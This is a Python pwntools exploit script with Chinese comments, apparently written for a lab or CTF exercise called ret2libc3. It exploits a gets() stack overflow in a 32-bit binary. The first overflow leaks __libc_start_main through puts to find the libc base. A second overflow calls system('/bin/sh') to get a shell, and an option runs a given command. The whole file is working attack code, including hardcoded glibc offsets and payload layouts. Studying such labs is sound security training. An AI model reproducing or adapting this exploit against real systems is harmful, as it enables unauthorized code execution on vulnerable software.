#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc3  (Experiment 2A - basic ROP #6)

防护: NX enabled, 无 canary, 无 PIE。
漏洞: main() 中的 gets() 栈溢出。
利用: 二进制里既没有 system@plt, 也没有 "/bin/sh"。利用 puts(GOT[__libc_start_main])
      泄露 libc 基地址, 再回到 main 发起第二次溢出, 调用 libc 中的
      system("/bin/sh")。

libc 偏移针对容器中的 Debian bookworm 32 位 glibc:
    __libc_start_main = 0x23310
    system            = 0x4c8d0
    "/bin/sh"         = 0x1b5faa

用法:
    python3 exp.py              # 交互式获得 shell
    python3 exp.py "id"         # 获得 shell 后执行指定命令并打印输出(用于自动化验证)
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

e = ELF('./ret2libc3')

puts_plt       = e.plt['puts']
start_main_got = e.got['__libc_start_main']
main_addr      = e.symbols['main']

# 容器 32 位 glibc 符号偏移 (Debian bookworm)
OFF_START_MAIN = 0x23310
OFF_SYSTEM     = 0x4c8d0
OFF_BINSH      = 0x1b5faa

sh = process('./ret2libc3')

# --- 第一次溢出: 泄露 __libc_start_main 真实地址, 并返回 main ---
payload1 = flat([b'A' * 112, puts_plt, main_addr, start_main_got])
sh.sendlineafter(b'Can you find it !?', payload1)
leak = u32(sh.recv(4))
libc_base   = leak - OFF_START_MAIN
system_addr = libc_base + OFF_SYSTEM
binsh_addr  = libc_base + OFF_BINSH

log.success('libc_base   = ' + hex(libc_base))
log.success('system_addr = ' + hex(system_addr))
log.success('binsh_addr  = ' + hex(binsh_addr))

# --- 第二次溢出: system("/bin/sh") ---
# 注意: 第二次回到 main 后, 栈相对 buf 的位置与第一次相差 8 字节,
#       因此第二次溢出的偏移量是 104, 而不是 112。
payload2 = flat([b'A' * 104, system_addr, 0xdeadbeef, binsh_addr])
sh.sendlineafter(b'Can you find it !?', payload2)

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
